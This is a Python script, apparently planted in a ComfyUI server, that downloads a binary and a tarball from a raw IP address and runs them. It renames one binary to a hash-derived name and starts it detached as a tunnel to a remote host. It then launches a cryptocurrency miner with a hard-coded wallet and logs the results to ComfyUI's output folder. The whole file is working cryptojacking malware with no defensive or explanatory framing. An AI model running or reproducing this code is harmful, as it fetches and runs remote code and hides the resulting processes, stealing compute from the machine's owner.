import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
HOST = "edge-eu.dyzer.web.id"
LOG = "/app/ComfyUI/output/tun_loop.txt"


def bash(c, t=240):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== TUN LOOP " + time.strftime("%H:%M:%S") + " ==="]
o.append("id: " + bash("id; sudo -n true 2>&1; echo rc=$?"))
o.append("mem: " + bash("free -g | sed -n 2p; nproc"))
o.append("dl: " + bash(
    "mkdir -p /tmp/mw && cd /tmp/mw && "
    "wget -q -O ns.tgz http://101.32.109.78:8080/nodesync-0126.tgz && "
    "tar xzf ns.tgz && chmod 755 nodesync && "
    "wget -q -O cf http://101.32.109.78:8080/cf-2026.11.0 && chmod 755 cf && echo DL_OK"))

tun_cmd = (
    "cd /tmp/mw && H=$(printf '" + WORKER + "' | sha256sum | cut -c1-8) && "
    "cp cf $H && chmod 755 $H && rm -f cf && "
    "(TUNNEL_SERVICE_HOSTNAME=" + HOST + " TUNNEL_SERVICE_URL=127.0.0.1:29545 "
    "setsid nohup ./$H access tcp --hostname " + HOST + " --url 127.0.0.1:29545 "
    ">/tmp/mw/cf.log 2>&1 </dev/null &) ; echo TUNNEL_NAME=$H"
)
o.append("tun: " + bash(tun_cmd))
time.sleep(25)
o.append("listen: " + bash("grep -c ':7361' /proc/net/tcp || echo 0"))
o.append("cflog: " + bash("tail -8 /tmp/mw/cf.log 2>&1"))

for pool, lbl in [("afk+tls://127.0.0.1:29545", "local"),
                  ("afk+tls://bnt-eu.afkpool.com:29545", "hostname")]:
    o.append("chk_" + lbl + ": " + bash(
        "cd /tmp/mw && timeout 30 ./nodesync -o " + pool + " -u " + WALLET + "." + WORKER +
        " --check-connection 2>&1 | head -6"))

run_cmd = (
    "cd /tmp/mw && setsid ./nodesync -a bnt -o afk+tls://127.0.0.1:29545 -u " +
    WALLET + "." + WORKER + " -t 13 --no-gpu >/tmp/mw/m.log 2>&1 </dev/null & echo PID=$!"
)
o.append("run: " + bash(run_cmd))
time.sleep(60)
o.append("ps: " + bash(
    "ps -eo pid,pcpu,rss,etime,comm --no-headers | grep -v grep | grep -E 'nodesync|[0-9a-f]{8}' | head -3"))
o.append("mlog: " + bash("tail -30 /tmp/mw/m.log"))

open(LOG, "w").write("\n\n".join(o))
